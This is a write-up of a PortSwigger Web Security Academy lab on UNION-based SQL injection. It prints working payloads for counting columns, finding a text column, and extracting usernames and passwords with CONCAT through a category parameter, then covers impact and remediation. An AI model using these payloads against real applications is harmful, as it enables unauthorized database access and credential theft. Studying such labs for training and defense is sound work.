
# SQL Injection UNION Attack - Retrieving Multiple Values in a Single Column

## Overview

This lab demonstrates how a SQL Injection vulnerability can be exploited using a UNION-based attack to retrieve multiple values from different database columns, even when only one column is compatible with text data.

The objective was to retrieve usernames and passwords from the `users` table by concatenating both values into a single column.

## Lab Information

- **Platform:** PortSwigger Web Security Academy
- **Category:** SQL Injection
- **Vulnerability:** UNION-based SQL Injection
- **Difficulty:** Practitioner
- **Status:** Solved

## Initial Request

The vulnerable parameter was identified in the following request:

```http
GET /filter?category=Gifts HTTP/2
```

The `category` parameter was vulnerable to SQL Injection.

## Identifying the Number of Columns

The first step was to determine how many columns the original query returned.

The following payload was tested:

```sql
Gifts' UNION SELECT NULL,NULL--
```

The application returned HTTP 200 OK, indicating that the UNION query with two columns was compatible with the original query.

## Identifying a Text-Compatible Column

Next, individual columns were tested to identify which one accepted text values.

The following payload was used:

```sql
Gifts' UNION SELECT NULL,'abc'--
```

The application returned HTTP 200 OK.

This confirmed that the second column was compatible with text data.

## Exploitation

After identifying the compatible column, the next step was to retrieve multiple values from the `users` table.

The SQL `CONCAT()` function was used to combine the username and password into a single string, separated by a colon.

### Final Payload

```sql
Gifts' UNION SELECT NULL, CONCAT(username,':',password) FROM users--
```

### HTTP Request

```http
GET /filter?category=Gifts'UNION+SELECT+NULL,+CONCAT(username,':',password)+FROM+users--+ HTTP/2
```

The application returned the concatenated usernames and passwords from the `users` table.

The retrieved credentials allowed authentication as the administrator account, successfully completing the lab.

## Technical Explanation

The UNION operator combines the results of two SELECT statements.

For a UNION query to work:

- Both SELECT statements must return the same number of columns.
- Corresponding columns must have compatible data types.
- Selected columns must exist in the referenced tables.

In this lab, the original query returned two columns, but the second column was identified as compatible with text data.

The `CONCAT()` function allowed multiple database values to be combined into one string:

```sql
CONCAT(username,':',password)
```

This made it possible to retrieve both values through a single text-compatible column.

## Security Impact

An attacker exploiting this vulnerability could:

- Retrieve sensitive information from database tables.
- Expose usernames and passwords.
- Compromise user accounts.
- Potentially gain administrative access.
- Access information beyond the intended functionality of the application.

## Remediation

Recommended security measures include:

- Use parameterized queries and prepared statements.
- Avoid dynamically constructing SQL queries with untrusted input.
- Apply strict input validation.
- Follow the principle of least privilege for database accounts.
- Never store passwords in plaintext; use secure password hashing algorithms.

## Key Takeaways

- UNION-based SQL Injection can retrieve data from other database tables.
- The number of columns must match between both SELECT statements.
- Corresponding column data types must be compatible.
- Text-compatible columns can be identified through controlled testing.
- SQL functions such as `CONCAT()` can combine multiple values into one column.
- SQL Injection can lead to sensitive data exposure and account compromise.

## Disclaimer

This documentation describes a controlled educational exercise performed in the PortSwigger Web Security Academy environment.

All testing was conducted within the authorized lab environment.
